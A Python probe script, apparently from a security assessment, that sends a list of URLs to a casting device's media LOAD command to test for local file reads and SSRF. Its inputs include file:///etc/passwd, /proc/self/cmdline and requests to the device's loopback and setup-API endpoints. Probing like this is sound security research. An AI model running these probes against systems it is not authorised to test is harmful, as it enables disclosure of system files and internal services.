#!/usr/bin/env python3
"""Test which URL schemes the Default Media Receiver LOAD fetcher accepts:
file:// (local read), ftp://, https://, and internal http endpoints (SSRF into the device's
own setup API / loopback services). Oracle = HTTP server logs on mido + device response state.
Read-only; no payload injection."""
import json, subprocess, sys, time, re, argparse
MINI="192.168.9.96"
cases=[
 ("file:///etc/hostname", "text/plain"),
 ("file:///etc/passwd", "text/plain"),
 ("file:///proc/version", "text/plain"),
 ("file:///proc/self/cmdline", "text/plain"),
 ("file:///data/local/tmp/x.mp3", "audio/mpeg"),
 ("file://localhost/etc/hosts","text/plain"),
 ("ftp://192.168.9.72:8080/x.mp3","audio/mpeg"),
 ("http://192.168.9.96:8008/setup/eureka_info","application/json"),
 ("http://192.168.9.96:8443/setup/eureka_info","application/json"),
 ("http://127.0.0.1:8008/setup/eureka_info","application/json"),
 ("http://127.0.0.1:9000/","application/octet-stream"),
 ("http://127.0.0.1:10001/","application/octet-stream"),
 ("https://192.168.9.72:8443/x.mp3","audio/mpeg"),
]
out=[]
for url,ct in cases:
    t0=time.time()
    p=subprocess.run([sys.executable,"cast_load2.py",MINI,"192.168.9.72","--type",ct,"--url",url],
                     capture_output=True,text=True,timeout=90)
    txt=(p.stdout+p.stderr)
    st=re.findall(r"(playerState[^\n]*|IDLE[^\n]*|ERROR[^\n]*|status[^\n]*)",txt)
    rec={"url":url,"ctype":ct,"rc":p.returncode,"tail":txt[-600:],"states":st[-4:]}
    out.append(rec)
    print(f"[{time.time()-t0:.0f}s] {url} -> {st[-2:] if st else 'n/a'}",flush=True)
json.dump(out,open("logs/load_scheme_probe.json","w"),indent=1)
print("wrote logs/load_scheme_probe.json")
